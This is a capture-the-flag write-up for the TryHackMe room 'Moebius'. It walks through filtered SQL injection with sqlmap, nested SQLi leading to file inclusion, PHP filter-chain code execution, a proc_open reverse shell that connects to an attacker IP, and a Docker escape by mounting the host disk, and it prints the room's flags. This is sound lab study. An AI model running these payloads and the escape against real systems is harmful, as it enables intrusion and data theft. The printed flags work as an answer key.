---
tags:
  - CTF
  - TryHackMe
  - writeup
  - device-mount
  - disabled-functions-bypass
  - docker-escape
  - lfi
  - linux
  - nested-sqli
  - php-filter-chain
  - rce
  - sqli
difficulty: Medium
platform: TryHackMe
date: 2026-03-25
status: Pwned ✅
flags:
  flag: THM{ddb3254b89803ca177d7d11024e7935a}
  user: THM{ddb3254b89803ca177d7d11024e7935a}
  root: THM{2ba37995df993f1294e7c155ce7ef929}
---

# Moebius — TryHackMe

| Field      | Value                                                                                                                                  |
| ---------- | -------------------------------------------------------------------------------------------------------------------------------------- |
| Platform   | TryHackMe                                                                                                                              |
| Room URL   | [https://tryhackme.com/room/moebius](https://tryhackme.com/room/moebius)                                                               |
| Difficulty | Hard                                                                                                                                   |
| Category   | Web / Docker Escape                                                                                                                    |
| Tags       | `#thm` `#sqli` `#nested-sqli` `#lfi` `#php-filter-chain` `#rce` `#disabled-functions-bypass` `#docker-escape` `#device-mount` `#linux` |

## Summary
Cat-picture gallery site. `album.php?short_tag=` is SQLi-injectable but filtered (blocks `;` and `/`). Exploit nested SQLi to control the `path` parameter in `image.php`, achieving LFI. Convert LFI to RCE via PHP filter chain (no file write needed). Bypass PHP disabled functions to shell inside Docker. Escape container by mounting host device. Root flag lives in the MySQL `secrets` table — directly accessible via SQLi.

## Flags

|Flag|Value|
|---|---|
|User flag|`THM{ddb3254b89803ca177d7d11024e7935a}`|
|Root flag|`THM{2ba37995df993f1294e7c155ce7ef929}`|

## Enumeration
bash

```bash
echo "<IP> moebius.thm" >> /etc/hosts
nmap -sVC -T4 moebius.thm
# 22/SSH, 80/HTTP
# Gallery: /album.php?short_tag=cute|smart|fav
# Images loaded via /image.php?hash=...&path=...
```

## Step 1 — SQLi Filter Discovery

bash

```bash
# Test: smart' AND 1=1-- -  → "Hacking attempt"
ffuf -u 'http://moebius.thm/album.php?short_tag=FUZZ' \
  -w /usr/share/seclists/Fuzzing/special-chars.txt \
  -mr 'Hacking attempt'
# Blocked: ; and /  — neither needed for the attack
```

## Step 2 — sqlmap → Root Flag via DB

bash

```bash
sqlmap -u "http://moebius.thm/album.php?short_tag=smart" \
  --level 5 --risk 3 --batch --dbs --tamper=space2comment
# DBs: information_schema, web

sqlmap -u "http://moebius.thm/album.php?short_tag=smart" \
  -D web -T secrets --dump --batch
# Root flag: THM{2ba37995df993f1294e7c155ce7ef929}
```

## Step 3 — Nested SQLi → LFI

`short_tag` query result populates `path` in `image.php`. UNION inject to return an arbitrary file path — `image.php` includes it, achieving LFI.

bash

```bash
# UNION SELECT with path column returning /etc/passwd
# image.php fetches path=/etc/passwd → contents returned
```

## Step 4 — PHP Filter Chain → RCE (no file write)

bash

```bash
# https://github.com/synacktiv/php_filter_chain_generator
python3 php_filter_chain_generator.py --chain '<?php system($_GET["cmd"]); ?>'
# Outputs a php://filter/... URI

# Inject as path via nested SQLi
curl "http://moebius.thm/image.php?path=<filter_chain_uri>&cmd=id"
# uid=33(www-data) — inside Docker
```

## Step 5 — Bypass disable_functions → Shell

bash

```bash
# system/exec/shell_exec disabled — use proc_open
# Payload: <?php proc_open('bash -i >& /dev/tcp/<IP>/4444 0>&1', [...], $p); ?>
nc -lvnp 4444
# www-data shell inside Docker container
```

## Step 6 — Docker Escape → User Flag

bash

````bash
fdisk -l          # /dev/xvda1 — host partition
mkdir /mnt/host
mount /dev/xvda1 /mnt/host
cat /mnt/host/home/*/user.txt
# THM{ddb3254b89803ca177d7d11024e7935a}
```

## Attack Chain Summary
```
album.php SQLi (filtered) → sqlmap → secrets table → root flag

short_tag nested SQLi → controls path in image.php → LFI
  → php_filter_chain_generator → RCE via LFI include
  → proc_open bypass disable_functions → www-data in Docker
  → fdisk + mount /dev/xvda1 → host user flag
````

> [!tip] Root Flag via SQLi Before RCE
> The root flag was in the MySQL `secrets` table, directly accessible via sqlmap. In real engagements, always check what data is exfiltrable via SQLi before investing effort in OS-level RCE -- it may be faster.

> [!warning] PHP disable_functions Is Not a Security Boundary
> `system`, `exec`, and `shell_exec` were disabled, but `proc_open` still worked. Always check `proc_open()`, `popen()`, `pcntl_exec()`, and FFI when standard execution functions are blocked.

> [!important] Docker Escape via Block Device Mount
> If you have root inside a container with `SYS_ADMIN` capability, run `fdisk -l` to find host partitions and mount them. This is a recurring pattern (also seen in Sweettooth Inc).

## Key Concepts

**Nested SQLi** — injecting one parameter to control a downstream parameter in a second endpoint. One injection point, two levels of effect.

**PHP Filter Chain RCE** — `php://filter` chains produce arbitrary bytes including valid PHP. LFI alone becomes RCE without writing any file. Tool: `php_filter_chain_generator` by synacktiv.

**disable_functions bypass** — blocks function names, not all execution primitives. `proc_open()`, `popen()`, FFI frequently work when standard execution functions are disabled.

**Docker escape via block device mount** — same pattern as Sweettooth Inc. Root in container + `SYS_ADMIN` capability = `fdisk -l` + `mount` = full host filesystem access.

## Tools

|Tool|Purpose|
|---|---|
|`sqlmap`|SQLi enumeration and exploitation|
|`ffuf`|Fuzz blocked characters|
|`php_filter_chain_generator`|PHP filter chain RCE payloads|
|`fdisk` + `mount`|Container escape via host device|

## Lessons Learned

1. Filtering `;` and `/` is not SQLi protection — parameterized queries only.
2. PHP filter chains make LFI sufficient for RCE without a writable directory.
3. Root flag in DB reflects real-world data exfiltration priorities — SQLi can be faster than OS RCE.
4. Container escape via device mount is a recurring pattern — always check `fdisk -l` as container root.

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning / service enumeration |
| `ffuf` | Directory / parameter fuzzing |
| `sqlmap` | SQL injection automation |
| `netcat` | Reverse shell listener / networking |
| `curl` | HTTP requests / API interaction |
| `ssh` | Remote shell access |
| `mysql` | Database access / credential harvesting |

---

*TryHackMe — Moebius | Pwned*
